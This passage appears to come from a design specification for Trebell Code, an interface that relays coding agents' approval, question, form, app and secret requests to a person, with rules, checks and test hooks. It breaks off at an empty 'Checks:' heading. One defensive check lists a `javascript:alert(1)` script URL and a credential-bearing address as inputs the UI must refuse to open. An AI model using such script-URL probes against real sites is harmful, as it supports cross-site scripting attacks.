  - f. Given a file picked while the upload helper loads, cancelling the question prevents any upload from starting. The next question gets neither its files nor its answer.
  - g. Given a question of several lines with a list and a piece of code, then each line stands on its own and the code is in the code face.
  - h. Given a question with three options and the keyboard in no field, when the person presses 2, then the second is picked and the keyboard is on Submit. Given the keyboard in the composer, then 2 is typed there.
  - i. Given an answer of two lines and a picture pasted into it, when the person presses Enter, then both go with it.
  - j. Given words typed and a file attached, when the turn is stopped, then both are in the composer of that thread.
  - k. Given an option with a `preview`, then its lines stand under that option, unbroken.
- **Test hooks:** `data-tb="request.question"` with `data-tb-request-id`; `data-tb="question.part"`; `data-tb="question.option"` with `aria-pressed`; `data-tb="question.preview"`; `data-tb="question.own"`; `data-tb="question.attach"`; `data-tb="question.file"`; `data-tb="question.submit"`; `data-tb="question.cancel"`.
- **Sources:** `ui/src/components/QuestionModal.jsx:29-104`; `ui/src/App.jsx:3232`, `:4977-4978`; `src/agent-relay.mjs:3082-3090`; WIRE-REQUEST-01; LEDGER-REQ-1, LEDGER-REQ-3, LEDGER-REQ-4, LEDGER-REQ-10, LEDGER-REQ-12.

### REQUEST-ASKER-01 Which subagent asks

- **Milestone:** M2 (Claude Code, Codex, Muse Code), M4 (named a helper; helpers in threads of their own).
- **What the person sees:** the card of a step that a subagent wants to take starts with "Asked by the subagent Explore (Find where offsets are read)." From M4 a subagent is called a helper everywhere, and the line reads "Asked by the helper Explore (Find where offsets are read)." A question from a subagent has the same line under its title. A card of the main agent's names nobody.
- **States:** the main agent asks / a subagent asks, while the turn runs or after it.
- **Data:** Claude Code names the subagent on each request (`agentID`) and what it is as it starts (`task_started`: its kind and its task). Codex's sub-agents work in threads of their own, each with the thread that spawned it, a name and a role (`thread/started`). Muse Code's cards already name theirs (`museApprovalCard`). The server writes the line (`askedBy`, `src/approval-card.mjs`), first in an approval's `reason`, else as `trebellAsker`. From M4 (S4-129) the same words with "helper", for every window, and for a helper thread its name and its task (`delegation`, `src/agent-relay.mjs:3686-3692`).
- **Rules:**
  - The request shows in the thread whose agent started the subagent, and in Codex too, where the subagent's own thread has no window.
  - The answer goes to the subagent that asked.
  - A subagent can ask after the main agent has answered. Its card then shows with no "Deny and stop", as no turn runs. In Codex a subagent's card offers no note either: it would reach the main agent.
  - A subagent that its harness does not name reads "Asked by a subagent.", from M4 "Asked by a helper."
- **Checks:**
  - a. Given Claude Code's subagent Explore wants to run `npm test`, then the card's first line names it and its task.
  - b. Given the main agent has answered and the subagent asks, then its card shows and names it, and its answer reaches it.
  - c. Given a sub-agent of Codex's asks, then the card shows in the thread that spawned it, with its name.
  - d. (M4) Given check a, then the line reads "Asked by the helper Explore (…).", in a classic window too.
- **Test hooks:** `data-tb="request.asker"`.
- **Sources:** `askedBy`, `src/approval-card.mjs`; `src/claude-agent-session.mjs`; `receive`, `src/codex-threads.mjs`; LEDGER-REQ-25.

### REQUEST-KEPT-01 A question and its answer stay in the thread

- **Milestone:** M2, M4 (a question that outlives a restart).
- **What the person sees:** once a question is answered, its place in the turn keeps it: the question as the agent wrote it, under it "You said: vitest", the files that went with it, and "Other choices: node --test, jest". It stays in view when the turn folds, and is there after a reload and in every window. A question that went away without an answer keeps "Not answered". In another window than the one that shows its card it reads "Waiting for an answer".

  From M4 a question that waited as Trebell Code closed is still there when it runs again: its card shows in its place, with "Trebell Code was closed while this waited. Your answer goes to the agent as a message." An answer goes as the person's next message, each part under the question it answers, and the agent goes on from there. Cancel leaves the question as not answered.
- **States:** waiting / answered / unanswered (cancelled, withdrawn by its harness, its turn stopped, Trebell started again); from M4 waiting again after a restart.
- **Data:** the turn's item `question` (WIRE-SHAPE-02), made from the questions of the request and the answers the window gave (`askedQuestions`, `src/asked-questions.mjs`). A question a harness asks with a call of its own tool is kept on that call, which then has no other row. For any other harness it is an item of its own. Codex keeps neither, so Trebell's notes of the turn do (WIRE-CODEX-01). From M4, S4-129: as Trebell Code starts, a question that still reads waiting on a turn that was cut off keeps that state with `outlived` true (`questionItem`, `src/asked-questions.mjs:54`, gives it as unanswered today), with all its choices; the server asks it again as `item/tool/requestUserInput` with `trebellOptional` true and `trebellOutlived` true, and brings the answer to the agent as today's late answers are (`answerMessage`, `src/asked-questions.mjs:46-51`; REQUEST-OPEN-01).
- **Rules:**
  - The item is there from the moment the agent asks, so the question keeps its place among the turn's steps. While its card shows in this window the card is its row.
  - An answer to a `secret` question is kept nowhere: the thread says that one was given.
  - An answer that did not reach the agent says so under it with the harness's reason ("OpenCode refused the answer (...), so the turn went on without it."), since the call that asked has no row of its own to read failed (the item's `note`).
  - The question's words up to 4,000 characters, 20 questions of a request with 50 choices each, and up to 20,000 characters of the person's own words.
  - The classic shows the same item as a finished step, "Asked: Which runner should the new test use?", which opens to the answer.
  - From M4 a turn that waited for an answer when it was cut off does not go on by itself after the restart, also with "Continue threads after a restart" on: the answer carries it on (RECOVERY-RESTART-01).
  - From M4 the card holds nothing up: it never queues, and the thread's row says that it waits for an answer, as before the restart. It goes with an answer, with Cancel, and with any other message the person sends, after which the question reads "Not answered".
  - From M4 a question that asked for a secret, an approval and a form do not come back: the step they belonged to is gone. They read as today, and the turn's end says why (RECOVERY-RESTART-01).
- **Checks:**
  - a. Given a question of Claude Code's with the choices "node --test" and "vitest", when the person picks "vitest", then the thread keeps the question, "You said: vitest" and "Other choices: node --test", also after a reload, and shows no other step for that call.
  - b. The same for Codex, OpenCode, Muse Code, Cursor, Grok Build and Antigravity.
  - c. Given a question whose turn is stopped, then it reads "Not answered".
  - d. Given an answer to a `secret` question, then no frame, no stored turn and no row holds it.
  - e. Given an answer that OpenCode 2 refuses, then the kept question shows the answer and OpenCode's reason, also after a reload, while the turn goes on.
  - f. (M4) Given a question with two choices waiting in each of the eight harnesses, when Trebell Code is ended and started again, then its card is there with both; "vitest" picked starts one turn whose message is the question and "vitest", and the kept question reads "You said: vitest", also after a reload.
  - g. (M4) Given such a question and another message sent, then the card goes and the question reads "Not answered".
  - h. (M4) Given a restart with "Continue threads after a restart" on, then the turn that waited for the answer does not go on until it is given, and another one that was working does.
- **Test hooks:** `data-tb="turn.request"` with `data-tb-state="kept"`; `data-tb="asked.question"`; `data-tb="asked.answer"`; `data-tb="asked.files"`; `data-tb="asked.others"`; `data-tb="asked.note"`; from M4 `data-tb="request.question"` with `data-tb-outlived`.
- **Sources:** `src/asked-questions.mjs`; `keepQuestions`, `src/agent-relay.mjs`; `answer`, `src/codex-threads.mjs`; REQUEST-QUESTION-01; WIRE-SHAPE-02.

### REQUEST-OPEN-01 A question that holds nothing up

- **Milestone:** M2 (Codex).
- **What the person sees:** the question's card in its place in the turn, with "The work goes on meanwhile. Answer when you like." under its title. The turn goes on beside it, the working line keeps its clock, and the thread's row does not say that it waits. The card stays when the turn ends and folds. An answer given while the turn runs goes into it. One given later goes as the thread's next message, which starts a turn. The question then stays in the thread with its answer (REQUEST-KEPT-01).
- **States:** waiting, beside a turn that runs or after it / answered / cancelled.
- **Data:** the request `item/tool/requestUserInput` with `trebellOptional: true`. Codex asks in two ways: a message it sends on its way, with `questions` (each a `title` and its `options`), and a request of its own with `isBlocking: false` (WIRE-CODEX-02).
- **Rules:**
  - The answer to a request goes back on that request for as long as Codex waits for it there. Any other answer goes as the person's own message, each part under the question it answers: "Which folder?", then "lib".
  - Cancel answers nothing and sends nothing.
  - Questions like this never queue and never hide another: the next question that does hold a turn shows as usual.
  - A question that asks for a secret is never answered by a message. It goes when Codex stops waiting for it.
  - The card goes with its thread, or when Trebell stops. The thread then keeps the question as not answered, and the person can still write.
- **Checks:**
  - a. Given Codex asks "Which folder?" in a message on its way, then the card shows, the turn goes on and the thread's row reads working, not waiting.
  - b. Given that turn still runs, when the person picks "lib", then Codex gets "Which folder?" and "lib" in that turn.
  - c. Given that turn has ended, when the person answers, then the same words start the next turn.
  - d. Given a request with `isBlocking: false` that Codex still waits for, then the answer goes back on it and no message is sent.
  - e. Given such a card and a question that holds the turn, then both show.
- **Test hooks:** `data-tb="request.open"`; `data-tb="question.count"` (REQUEST-QUESTION-01).
- **Sources:** `askOpen`, `src/codex-threads.mjs`; `tellAgent`, `src/agent-relay.mjs`; `answerMessage`, `src/asked-questions.mjs`; WIRE-CODEX-02.

### REQUEST-ANSWER-01 Answering a card

- **Milestone:** M1, M4 (the cross of an app's card; what a card holds is there again after a reload).
- **What the person sees:** a press on a card's button answers that card, once: the buttons go quiet while the answer is on its way, and the card then becomes its line, which says what was answered ("Allowed once", "Allowed for this session", "Denied", the option chosen, "Answered", "Cancelled"). With the keyboard in a question or form card, Escape is its Cancel; no Escape answers an approval card. An answer that cannot reach the server keeps the card as it was, with the person's choice, answers and files, says the answer was not sent, with the reason, and offers Send again. Once the connection is back, the server asks the request again on it, under the same id, if it still waits for this window, and Send again answers it. If the server gave the request to another window while this one was away (a classic window open beside it), the card offers nothing more to press and reads "Waiting for an answer in another window" until that window answers it or it ends, and then "No longer waiting for an answer".
- **States:** waiting / answering / answered / not sent / waiting in another window.
- **Data:** the answer, sent on the socket the request came on under its id (WIRE-SOCKET-01; WW-REQ-1, WW-REQ-8); a socket that closes hands each request it held at once to the newest open window that answers its method, and a request no open window answers waits, to be asked of the next window whose `initialized` comes, under the same id (the close, `src/agent-relay.mjs:3130-3138`; `askAgain` and `holderFor`, `:947-959`; WIRE-REQUEST-01); a window is asked every request that waits for it as its `initialized` comes, before the server answers anything the window asks after that (`:3111`); an answer from a window that no longer holds its request is dropped (`:3107`), and `serverRequest/resolved` goes to the request's holder only (`:978`, `:990`); whether the thread still waits on the person, its record's `pending` (WIRE-FEED-03); the classic answers a card once, only to a press aimed at it (`answeringClick` and `ignorePressRest`, `ui/src/App.jsx:715-719`; `ui/src/components/ThreadSidebar.jsx:38-46`).
- **Rules:**
  - One answer per card: the second click of a double click, even one that moved a few pixels, or a held Enter, answers nothing more, never lands on the next card that comes up under the pointer, and selects nothing on the page behind (COMPONENT-PRESS-01).
  - An Escape that answers a question or form does nothing else: no command bound to Escape runs, so the turn that asked keeps running (KEYS-LAYER-01).
  - Only a press of its own answers: an Escape already held down as the card comes up, or pressed while the keyboard is outside the card, answers nothing.
  - From M4 a card of an app or an MCP server (REQUEST-APP-01) has a cross, and Escape in it cancels it as in a question. An approval of a step of the agent's own has neither.
  - From M4 what the person has put into a card that waits is not lost with the window: the options picked, the words, the files that are in, the values of a form and the line for a word why wait in the browser (PANEL-MEMORY-01, `answer`, then the thread and the item or the request the card is for) and stand in the card again when it is asked anew, after a reload, in a window opened again, and in a question that outlived Trebell Code (REQUEST-KEPT-01). They leave the browser with the answer and with Cancel. When the card does not come again, the words and files go into the message box, as REQUEST-QUESTION-01 has it, and the values of a form are dropped with its request (REQUEST-FORM-01). Of a part marked `secret` nothing is kept.
  - A card's answer goes on the connection the request came on. A card of a connection that has since dropped waits for the new one. The server asks again on it, under the same id, every request that still waits for this window, before it answers anything the window asks after its `initialized`: such a request takes its card's place (one card per id, REQUEST-PLACE-01). A card whose request has not come again by the first such answer went to another window meanwhile, or was settled (WIRE-REQUEST-01): it offers nothing more to press, and reads "Waiting for an answer in another window" while its thread's record still has `pending` of the card's kind, else "No longer waiting for an answer".
- **Checks:**
  - a. Given two approvals waiting, one after the other, when the person double clicks Allow once on the first, then only the first is answered, once, and the second still waits.
  - b. Given a question card with the keyboard in it, when the person presses Escape twice quickly, then one Cancel is sent and no other command runs.
  - c. Given only the new UI open and its socket dropped before an answer goes, then the card says the answer was not sent and offers Send again; once the socket is back and the request is asked again, Send again answers it once.
  - d. Given a classic window open too and an approval card waiting in the new UI, when the new UI's socket drops before the answer goes and comes back, then the classic window has the approval, and once the server has answered the new connection's first read, the new UI's card reads "Waiting for an answer in another window" with no Send again; once the classic window answers it, the card reads "No longer waiting for an answer".
  - e. (M4) Given a question with "vitest" picked and two lines written, when the window is loaded again, then the card has both; the same after Trebell Code was ended and started again; given it answered in another window meanwhile, then the two lines are in the thread's message box; given a form with three fields filled in and a reload, then they are filled in, and once it was declined the browser holds none of them.
- **Test hooks:** `data-tb="request.notSent"` with `data-tb="request.sendAgain"`; `data-tb="request.moved"`; `data-tb="turn.request"` with `data-tb-state` (`moved` while the request waits in another window).
- **Sources:** `src/agent-relay.mjs:947-959`, `:978`, `:990`, `:3106-3107`, `:3111`, `:3130-3138`; WIRE-REQUEST-01; WIRE-FEED-03; `ui/src/App.jsx:715-719`; `ui/src/components/ThreadSidebar.jsx:38-46`; LEDGER-REQ-2, LEDGER-REQ-5, LEDGER-REQ-6, LEDGER-REQ-8, LEDGER-REQ-13, LEDGER-REQ-55, LEDGER-REQ-57.

### REQUEST-REFUSE-01 Saying no, and why

- **Milestone:** M2.
- **What the person sees:** the approval card of a step has a line to write in, "Say why, or what to do instead". Left empty, the card is as it was. With words in it, its refusing button says so ("Deny with this note", or in the harness's own word, "Reject with this note"), and Enter in the line does the same; Shift+Enter starts a new line. "Deny and stop" refuses the step and stops the turn. The card then reads "Denied, and told the agent: Use yarn here.", or "Denied, and the turn stopped". While such a card waits, a message in the composer can go as the refusal: "Deny with this" beside the send button. In the thread the refused step says "Not run: it was not approved. You said: Use yarn here.", also after a reload.
- **States:** no words / words to go with the refusal / refused with a note / refused and stopped.
- **Data:** the request's `trebellRefusal`, what a refusal of it can carry: `note`, `stop`; the answer `{decision:"decline", note}` or `{decision:"decline", stop:true}` (WIRE-REQUEST-01); how each harness gets the note:

  | Harness | The note |
  |---|---|
  | Trebell Native | with the refused call's result, which its model reads |
  | Claude Code | with the refusal's message |
  | OpenCode 1 and 2 | with the refusal's reason |
  | Muse Code | with the refusal, where Muse's choice takes one; else into the running turn |
  | Codex, Grok Build, Antigravity | into the running turn, right after the refusal |
  | Cursor, and an Antigravity server from before Google's own program | as the next message, once the turn ends |

- **Rules:**
  - The agent always gets the refusal first. A note that cannot go into the turn any more waits in the queue as the next message, and one that cannot be sent at all says so in the thread.
  - A note is the person's own words, up to 4,000 characters, given to the agent as such. Without one the agent reads what it always did.
  - Only a refusal carries a note. Allowing a step with words in the line leaves them unsent: they move to the composer.
  - "Deny and stop" is the turn's Stop (CONV-STOP-01) with this card's refusal: nothing of the turn runs in between.
  - A card with no turn of its own (a Muse Code workflow's agent) offers no stop, and a note only where Muse takes one. A card that no refusal can explain (a page to open, a device check, a step Codex's reviewer refused already) offers neither.
- **Checks:**
  - a. Given a card in each harness, when the person refuses with "Use yarn here.", then the harness gets its refusal and the agent reads the note, by the table.
  - b. Given a refusal without a note, then what the agent reads is unchanged.
  - c. Given "Deny and stop", then the turn ends as stopped and the harness is sent nothing more.
  - d. Given a card and "Use yarn here." in the composer, when the person presses "Deny with this", then the card is refused with it, and the composer is empty.
  - e. Given a note typed and then "Allow once", then the step runs and the note is in the composer.
- **Test hooks:** `data-tb="request.note"`; `data-tb="request.stop"`; `data-tb="composer.deny"`.
- **Sources:** `src/refusal-note.mjs`; `answerApproval`, `src/agent-relay.mjs`; WIRE-REQUEST-01; CONV-STOP-01; COMPOSER-FOLLOW-01.

### REQUEST-FORM-01 Typed forms and permission questions on the agent socket

- **Milestone:** M1 (refusal), M2 (form card for Native, Claude Code and ACP), M4 (what was filled in is there again after a reload).
- **What the person sees:** a card in the turn, headed "{server} asks", with the instructions, labelled fields in the supplied order and Cancel, Decline and Submit. Each field shows its hint, any default and, where needed, Required. A long card scrolls inside itself with the actions in reach. A failed check shows the first problem inside the card, keeping all the entries. After a successful send only "Answered", "Declined" or "Cancelled" remains, even after the turn folds. A Claude Code request for permission alone has Allow session and Allow once instead of the fields and Submit, with a line naming how long the person allowed it.
- **States:** waiting / invalid / answer not sent / answered / moved / settled / refused.
- **Data:** `mcpServer/elicitation/request`, its `threadId`, `serverName`, `message`, `requestedSchema` and `_meta.trebell_source` (WIRE-REQUEST-01). The relay supplies the owning thread even when a harness uses another id. Native can omit `mode`; otherwise it is `form`.
- **Rules:**
  - A typed form takes only a flat object with at least one usable property. Every required key must name a field. If even one property, choice, default or rule cannot be represented safely, refuse the whole request. Never offer a grant on a typed form. Refuse a link, a device challenge or a mixture of a permission and fields. From M4 a link comes as a card of its own (REQUEST-APP-01).
  - A permission question is the one exception to refusing a request without fields. It needs the relay's own thread id, a server name and a nonblank message, `mode:"form"`, an object schema with an explicit empty properties object and no requirements, and exactly `_meta:{trebell_source:"claude",persist:["session"]}`. A handover can arrive before the list: never offer an Allow until the owner is known to be Claude Code. Refuse a different owner, extra metadata or a missing or malformed schema.
  - Show the server name and the entire message as plain text, then Cancel, Decline, Allow session and Allow once. These follow REQUEST-ANSWER-01, including local Escape for Cancel. Show the same Allow result lines as an approval. Never answer from a thread's access level or an earlier choice. Only Allow session asks the adapter to remember this answer for this server and message; no permission is saved in the window (WIRE-REQUEST-01).
  - Show strings as text fields, numbers and integers as number fields, booleans as checkboxes, a single choice as a list and several choices as a labelled group of checkboxes. Titles and instructions are plain text, never markup. If there is no field title, use its key. Show option titles but send their values.
  - A yes or no that is not required and has no default is a list with Yes, No and neither, and left alone it is not sent. Choices of one name show their value too. A list of choices followed by an optional text field named after it (`server`, `server_other`) is one question: the field stands under the choices without a heading of its own, and each goes back under its own key. A field of several choices that wants a number of them says so.
  - Use a multiline field for a string default with line feeds. Refuse a default with a carriage return that the field would change. A password field is never collected here, even if optional. Reject a required choice if none of its values can pass the string checks, and a required group if its limit is zero.
  - Check required entries, string lengths and formats, finite numbers, whole numbers, lower and upper bounds, offered choices and selection counts. An address is only text: reject unescaped whitespace, never open or repair it. An empty required selection is missing. Omit empty optional fields. Keep false and zero. Editing clears the problem and the next Submit checks the whole form again.
  - Submit gives `action:"accept"`, the typed `content` of just these fields and `_meta:null`. Decline and Cancel give their own actions with `_meta:null` and no values: omit `content` for ACP, use `content:null` otherwise. Each action, including a local Escape for Cancel, follows REQUEST-ANSWER-01.
  - The draft stays with the waiting request, not the composer. Switching threads, scrolling a row away or getting the same request back after a drop does not lose it. A changed request, a handoff or a withdrawal ends that draft. Never repeat an entry in the result line, a log, saved data or another thread. From M4 the entries wait in the browser too, for as long as the request waits, so that a reload does not empty the form (REQUEST-ANSWER-01), and stand nowhere else.
  - A request the window cannot show gets the existing error -32601 at once: "The new UI of Trebell Code cannot show forms yet, so this form was not filled in." This is sent, not shown. Only a known thread gets the named server's warning (`request.form.refused`), kept through folding but not reload. Never guess a thread from a session id.
- **Checks:**
  - a. Given a usable schema but no owner, a conflicting mode or approval marker, or even one unreadable required key, then the request is refused and no pending card is left.
  - b. Given a long form on a narrow screen, when the person submits with a required group empty, then the visible error names that group. Once corrected a double click sends one typed answer, without empty optional entries.
  - c. Given an ACP form held by a classic window, when that window closes, then the viewer shows the same request in the relay's thread. The answer reaches the harness without starting another session or turn.
  - d. Given a draft in another thread, when the person declines or cancels, then the answer contains none of the draft, and the next request has only its own defaults.
  - e. Given a lost reply, then only a fresh press after redelivery resends it. A changed request under the same id cannot inherit the old selection or retry.
  - f. Given two lines of default text, then the field shows the same two lines that Submit sends. A form with a password field or impossible required choices is refused instead. A space in an address blocks Submit until corrected.
  - g. Given the same permission question under two ids, when the person double clicks Allow session, then only that request gets `persist:"session"`. Allow once on the second sends no grant. Decline, Cancel and Escape never send an acceptance.
  - h. Given a session choice that did not reach the server, only Send again on the redelivered question can retry it. A changed owner or message, a handoff or a withdrawal ends that choice.
- **Test hooks:** `turn.request` with `data-tb-kind="form"` and the state of REQUEST-PLACE-01; `request.form`, `form.field` with `data-tb-field-id`, `form.error`, `form.submit`, `form.decline`, `form.cancel`; `request.option` with `data-tb-decision` for each Allow; `turn.notice` with `data-tb-kind="form"` and `data-tb-tone="warning"` for a refusal.
- **Sources:** `src/agent-relay.mjs:1603-1605`, `:1763-1765`, `:3951-3960` and `src/claude-agent-session.mjs:1757-1781` as of `2e4c6853`; WIRE-REQUEST-01; CONV-REQ-01; CONV-NOTICE-01; LEDGER-REQ-18, LEDGER-REQ-61, LEDGER-REQ-62.

### REQUEST-APP-01 What apps and MCP servers ask for

- **Milestone:** M4.
- **What the person sees:** an app or an MCP server can want three things that are no form. Each has its card in the turn, under the step that waits (REQUEST-PLACE-01), headed with who asks:

  | It wants | The card | Its buttons |
  |---|---|---|
  | to use one of its tools | "Let Codex use Send mail in Gmail?", what the app and the tool are for, as the app says it, and each value the call has, on a line of its own | Deny; Always allow, only where the harness offers it, with "Codex keeps this, for every thread. Take it back in Settings, at the app."; Allow for this session, where it is offered; Allow once |
  | a page to be opened, to sign in or to confirm something | "linear asks you to open a page", its words, the whole address with its host strong, and "Trebell Code never reads what you enter there." | Decline; Open the page. After that press: "Waiting until you are done there.", with Open it again and, where the server cannot tell by itself, I have done it |
  | a proof that it is this person | "Confirm that it is you", with what for | Cancel; Confirm on this device |

  A cross in the card's head cancels the request, and so does Escape with the keyboard in the card: that says neither yes nor no, and the work goes on as if nobody had answered.
- **States:** waiting / its page opened, waiting for its end / answering / answered ("Allowed once", "Always allowed", "Declined", "You opened the page", "Confirmed", "Cancelled") / not sent, with Send again (REQUEST-ANSWER-01) / settled elsewhere.
- **Data:** Codex's three come as approvals already (`toolApproval` and `prompt`, `src/codex-requests.mjs:80-128`): `trebellTitle`, `reason`, the values in `command`, `trebellLink`, `approvalOptions`, and the proof asked of Codex as the person presses. In the other harnesses a request for a page (`mode` `url`) reaches a window as an elicitation today, which the new UI refuses (REQUEST-FORM-01): the Agent Client Protocol's (`elicitation`, `src/agent-relay.mjs:4344-4354`), Claude Code's (`:1881-1883`) and an MCP server's of Trebell Native (`:1720-1722`). S4-129 gives a window that said hello the card's shape for these too, with `trebellPage`:

  ```
  ← {"id":"agent-31","method":"item/tool/requestApproval","params":{"threadId":"th-41","turnId":"tu-8","trebellTitle":"linear asks you to open a page","reason":"Sign in to Linear to go on.","trebellPage":{"address":"https://linear.app/oauth/…","host":"linear.app","ends":"itself"},"approvalOptions":[{"decision":"decline","label":"Decline"},{"decision":"accept","label":"Open the page"}],"trebellCancel":true}}
  → {"id":"agent-31","result":{"decision":"accept"}}
  ← {"method":"trebell/request/page","params":{"requestId":"agent-31","threadId":"th-41","state":"done"}}
  ```

  `ends` is `itself` for a request with an `elicitationId`, whose end is reported: the Agent Client Protocol's `elicitation/complete` (`src/acp-agent-session.mjs:1115`), Claude Code's `elicitation_complete` (`src/claude-agent-session.mjs:1558-1560`), and a server's own `notifications/elicitation/complete`, to which Trebell Native's client listens from S4-129 on (`src/native-mcp-broker.mjs:186-189`). Its harness is told yes as the page opens. It is `asks` for any other, Codex's too, whose harness is told once the person says that they are done. Its row is an approval's; a classic window goes on getting what it gets.
- **Rules:**
  - The page opens only by the person's press, never as the card comes, and not a second time by itself. It opens as any web link does (`browser.links`, CONV-LINKS-01).
  - Only `https`, and `http` on this computer, can be opened. Any other address, and one with a name or a password in it, stands as text, with "This address cannot be opened here.", and the card has Decline alone.
  - What a server writes is text, never markup, with what a screen does not draw named (REQUEST-APPROVAL-01).
  - Always allow stands only where the harness offers it, and says who keeps it (LEDGER-REQ-40).
  - A press answers the card it was aimed at, once. The next card that comes up under the pointer waits for its own, also after a double click that moved a few pixels (COMPONENT-PRESS-01, LEDGER-REQ-38).
  - Escape and the cross cancel the card that has the keyboard and no other, pressed twice or held too, and a question behind it goes on waiting (KEYS-LAYER-01, LEDGER-REQ-37). An approval of a step of the agent's own has neither, as before (REQUEST-ANSWER-01).
  - An answer that did not reach the harness keeps the card with what was picked, and Send again (LEDGER-REQ-40). When the harness has gone meanwhile the card says so and offers nothing.
  - A sign-in of a server that Trebell Code itself runs is CONNECT-SIGNIN-01's, not a card.
  - On a phone's confirmation or a device check that is not there, the card says why: "This computer has no way to confirm it."
- **Checks:**
  - a. Given Codex asking for a tool of an app with `persist` `["session","always"]`, then the card has four buttons and says what Always allow means; given `persist` missing, then Deny and Allow once alone, and no such sentence (LEDGER-REQ-40).
  - b. Given a Cursor session that asks for a page, then no page opens until Open the page is pressed; pressed, it opens once, Cursor gets its yes, and the card ends when Cursor says that it is done (LEDGER-REQ-41).
  - c. Given Claude Code asking for a page without an `elicitationId`, then after the press the card waits, and "I have done it" gives the yes; given one with it, then the yes goes as the page opens, and the card ends once Claude Code reports the end.
  - d. Given two such cards and a question, when Escape is pressed twice in the first, then the first is cancelled and the other two wait (LEDGER-REQ-37).
  - e. Given a double click on Allow once that moves four pixels, and a second card coming up in its place, then the second waits (LEDGER-REQ-38).
  - f. Given `javascript:alert(1)`, `https://user:pw@example.com` and `http://localhost:9999/ok`, then the first two cannot be opened and the third can.
  - g. Given the harness ending while the answer is on its way, then the card says that it was not sent, with what was picked.
  - h. Given a form of an app with a required group left empty, then Submit says that it is required (LEDGER-REQ-39, REQUEST-FORM-01 b).
- **Test hooks:** `data-tb="request.approval"` with `data-tb-app` and `data-tb-asks="tool|page|proof"`; `data-tb="request.link"`; `data-tb="request.page"` with `data-tb-state="closed|opened|done"`; `data-tb="request.openPage"`, `data-tb="request.doneThere"`; `data-tb="request.option"` with `data-tb-decision="decline|always|session|accept"`; `data-tb="request.close"`; schemas `approvalParams`, `requestPage`.
- **Sources:** `ui/src/components/McpElicitationModal.jsx:1-180`; `ui/src/mcp-elicitation.js`; `src/codex-requests.mjs:80-128`; `src/agent-relay.mjs:1720-1722`, `:1881-1883`, `:3080-3081`, `:4344-4354`; `src/acp-agent-session.mjs:1115`, `:1265`; REQUEST-FORM-01; HARNESS-CODEX-01; LEDGER-REQ-37, LEDGER-REQ-38, LEDGER-REQ-39, LEDGER-REQ-40, LEDGER-REQ-41.

### REQUEST-SECRET-01 A card for a password, a token or a code

- **Milestone:** M4, with COMPOSER-SECRET-01.
- **What the person sees:** when an agent, or a command it runs, needs a password, a token or a code, a card asks for it: "Claude Code needs NPM_TOKEN", why in the agent's words ("To publish the package"), one field that shows dots, with Show while it is held, and what will become of it: "Commands of this thread can read it from a private file. The agent never sees it, and it stands nowhere in this thread." For how long is picked beside it: This turn, An hour, which it is as it comes, or Today. "Give it" sends it; "Refuse" says no, with the line for a word why (REQUEST-REFUSE-01).

  A command that asks at its own prompt, such as `git push`, `ssh` or `sudo`, has the same card: "git asks for the password of ada at github.com", and what is typed goes to that prompt alone.

  Once answered the card is one line: "You gave NPM_TOKEN, until 15:02", with "Forget it", or "You refused NPM_TOKEN".
- **States:** waiting / being given / given, until when / its time over / forgotten / refused / the step it was for is gone / could not be kept, with why, the field still filled.
- **Data:** S4-127. For every harness but Trebell Native, whose tools stay as they are, AGENTS-TOOLS-01 has the tool:

  ```
  ask_for_secret {"name":"NPM_TOKEN","why":"To publish the package"}
    → {"given":true,"file":"H:/home/secrets/th-41/NPM_TOKEN","until":"2026-12-24T15:02:00Z"}
    → {"given":false,"why":"The person refused: use the test registry."}
  ← {"id":"agent-32","method":"item/tool/requestUserInput","params":{"threadId":"th-41","turnId":"tu-8","questions":[{"id":"q1","header":"NPM_TOKEN","question":"To publish the package","secret":true,"required":true,"options":[]}],"trebellSecret":{"name":"NPM_TOKEN","for":"file","program":null}}}
  → {"id":"agent-32","result":{"answers":{"q1":{"answers":["…"]}},"trebellFor":"hour"}}
  ```

  The server keeps the value as COMPOSER-SECRET-01 says and answers the tool with the file's place, never with the value. `for` is `file`, `server`, or `prompt` for a command's own prompt: the server gives the processes of each harness the names under which `git`, `ssh` and `sudo` look for a program that asks in their place (`GIT_ASKPASS`, `SSH_ASKPASS` with `SSH_ASKPASS_REQUIRE=force`, `SUDO_ASKPASS`, which `sudo` uses without a terminal only while `DISPLAY` is set), a small one of its own that asks the server and hands the answer to that command. It shows the server a word that only the processes of this harness were given. The server finds out for itself which program started it and in which thread, by the programs above it and the step that runs that command, as AGENTS-BACKGROUND-01 finds programs; what neither `git`, `ssh` nor `sudo` started, or belongs to no thread that can be told, gets nothing. Where the person set one of these names themselves, theirs stays. In a WSL system and on a linked computer commands have no such program and end as today; `/secret` gives them a file there beforehand. In a thread of Trebell Native the program is there for its commands too; nothing of it is in a request to a model. A harness's own question marked secret (Codex's `isSecret`) is REQUEST-QUESTION-01's and shows in this card.

  The question's item (REQUEST-KEPT-01) keeps `given`, `{"id":"sc-5","name":"NPM_TOKEN","againAtMs":[1766553600000]}`, `id` null for a prompt and all of it null once it was refused, and never the value. Until when it is there the line asks as a tag in a message does (`GET /api/secrets`).
- **Rules:**
  - What is typed is in the field, on its way to the server and there. It is in no item, step, log, storage or draft, and a card that goes away, moves to another window or is loaded anew has an empty field. The card says so when that happens: "Type it again: it was kept nowhere."
  - A value that an MCP server needs, when an agent adds one (`add_mcp_server`, AGENTS-TOOLS-01), is asked for in the same card, with `for` `server` and the server's name: "It is kept with the MCP server docs, and stands nowhere in this thread." It has no time to pick, and is kept as CONNECT-KEYS-01 keeps such values.
  - It is asked for by name, and asks no approval. The same name asked for again within its time is answered without a card, and the line counts it: "asked for again at 14:20".
  - The words of the agent are text. A card names the program that asks and, for a prompt, the host and the account it named, so that nobody gives a password to the wrong one. "Give it" is never the first control to have the keyboard. In a lane under 480 px the times stand under the field and the buttons under them.
  - For `sudo` the card says "This gives the command the rights of an administrator.", and at every level but Full access the command itself was approved before (REQUEST-LEVEL-02).
  - A code from a phone or a mail is taken once: with "This turn" it goes when the turn ends.
  - A prompt that nobody answers for 5 minutes is answered with nothing, and the command ends as it does without a password. The tool waits for as long as the turn runs: when the harness's time for a call is over, the agent is told to call again, and the same call goes on waiting at the same card (AGENTS-TOOLS-01, REQUEST-PLACE-01).
  - Refused, the agent reads that it was, and the person's words. It does not ask for the same name again in that turn: a second call is refused without a card.
  - In a harness that takes no tools from Trebell Code the agent asks in words; the person answers with `/secret` (COMPOSER-SECRET-01).
  - On Windows `git` asks through its own window where Git's helper for sign-ins is set up, and then no card comes.
- **Checks:**
